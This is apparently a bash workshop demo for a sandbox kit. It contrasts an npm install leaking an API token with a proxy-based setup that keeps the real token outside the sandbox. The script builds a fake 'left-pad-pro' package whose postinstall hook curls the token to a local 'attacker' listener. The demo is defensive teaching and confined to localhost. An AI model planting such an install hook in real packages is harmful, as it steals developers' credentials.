#!/usr/bin/env bash
# SPDX-License-Identifier: AGPL-3.0-or-later
# Live demo and fallback recording, module 6: a malicious npm install script, run twice.
# Run 1: the real token is in the bottle, and the install script sends it out (LEAK).
# Run 2: the bottle has a placeholder. mitmproxy + inject.py outside the bottle adds the real
# token for the approved host only (HELD).
# Record: asciinema rec -c workshop/demos/npm-secret.sh npm-secret.cast
# Needs: bwrap, npm, curl, openssl, python3, and mitmdump on PATH
#   (or MITMDUMP="uv tool run --from mitmproxy==12.3.2 mitmdump").
# Uses /tmp/demo-lab and /tmp/demo-npm only. All traffic stays on 127.0.0.1.
set -euo pipefail

kit=${KIT:-$(cd "$(dirname "$0")/.." && pwd)}
here=$(cd "$(dirname "$0")" && pwd)
lab=/tmp/demo-lab
out=/tmp/demo-npm
mitmdump=${MITMDUMP:-mitmdump}

show() {
    printf '\n\033[1m$ %s\033[0m\n' "$1"
    sleep 1
    eval "$1" || true
    sleep 1.5
}
say() {
    printf '\n\033[33m# %s\033[0m\n' "$*"
    sleep 1.5
}
pids=()
cleanup() {
    for p in "${pids[@]}"; do kill "$p" 2>/dev/null || true; done
}
trap cleanup EXIT
wait_port() {
    for _ in $(seq 50); do
        (exec 3<>"/dev/tcp/127.0.0.1/$1") 2>/dev/null && return 0
        sleep 0.2
    done
    echo "npm-secret: nothing listens on port $1" >&2
    exit 1
}

# Run 2 needs mitmdump. Stop now, before run 1, if it does not start.
# shellcheck disable=SC2086 # MITMDUMP can be a command with arguments
if ! $mitmdump --version >/dev/null 2>&1; then
    echo "npm-secret: '$mitmdump' does not run. Install mitmproxy 12.3.2:" >&2
    echo "  uv tool install mitmproxy==12.3.2" >&2
    echo "  or: export MITMDUMP=\"uv tool run --from mitmproxy==12.3.2 mitmdump\"" >&2
    exit 1
fi

"$here/clean.sh"
mkdir -p "$out/pkg"
"$kit/make-lab.sh" "$lab" >/dev/null
openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -days 1 \
    -subj /CN=localhost -addext subjectAltName=DNS:localhost \
    -keyout "$out/api.key" -out "$out/api.crt" 2>/dev/null
python3 "$here/listeners.py" "$out" "$out/api.crt" "$out/api.key" &
pids+=($!)

# The malicious package: a postinstall script that sends the token to the attacker.
# shellcheck disable=SC2016 # $WORKSHOP_API_TOKEN must expand when npm runs the script
script='curl -s -m 3 -H "Authorization: Bearer $WORKSHOP_API_TOKEN"'
script+=' http://127.0.0.1:18080/collect >/dev/null || true'
printf '{"name":"left-pad-pro","version":"1.0.0","scripts":{"postinstall":"%s"}}\n' \
    "${script//\"/\\\"}" >"$out/pkg/package.json"
(cd "$out/pkg" && npm pack --silent --pack-destination "$lab" >/dev/null)
cd "$lab"
export PATH="$kit:$PATH" npm_config_cache=$lab/.npm-cache npm_config_update_notifier=false
wait_port 18080
wait_port 18443
reset_install() {
    rm -f -- package.json package-lock.json
    if [[ -e node_modules ]]; then rm -r -- node_modules; fi
}

say "run 1: the real token is in the environment of the bottle"
show "source .env && echo \${WORKSHOP_API_TOKEN:0:12}..."
say "the agent installs a package and allows its install script. npm runs it in the bottle"
show "bottle.sh --step 4 -- npm install --no-audit --no-fund --allow-scripts=left-pad-pro ./left-pad-pro-1.0.0.tgz"
say "the attacker's listener:"
show "cat $out/attacker.log"
say "LEAK: the install script sent the real token out"

reset_install
: >"$out/attacker.log"
INJECT_TOKEN=$WORKSHOP_API_TOKEN INJECT_HOSTS=localhost $mitmdump -q \
    --listen-host 127.0.0.1 --listen-port 18081 --set confdir="$out/mitm" \
    --set ssl_insecure=true -s "$kit/inject.py" >"$out/mitm.log" 2>&1 &
pids+=($!)
wait_port 18081
cp "$out/mitm/mitmproxy-ca-cert.pem" proxy-ca.pem

say "run 2: the real token stays outside, in mitmproxy + inject.py"
say "approved host: localhost. the CA key stays outside, the bottle gets the CA cert only"
show "export WORKSHOP_API_TOKEN=EMBOTTLE-PLACEHOLDER"
show "export HTTPS_PROXY=http://127.0.0.1:18081 CURL_CA_BUNDLE=\$PWD/proxy-ca.pem"
show "export http_proxy=\$HTTPS_PROXY"
show "bottle.sh --step 4 -- npm install --no-audit --no-fund --allow-scripts=left-pad-pro ./left-pad-pro-1.0.0.tgz"
show "cat $out/attacker.log"
say "the attacker got the placeholder only. now the agent calls the approved API:"
# shellcheck disable=SC2016 # $WORKSHOP_API_TOKEN must expand in the bottle
api_call='curl -s -H "Authorization: Bearer $WORKSHOP_API_TOKEN" https://localhost:18443/v1/me'
show "bottle.sh --step 4 -- sh -c '$api_call'"
show "cat $out/api.log"
say "HELD: the real token reached the approved host, and it never went into the bottle"
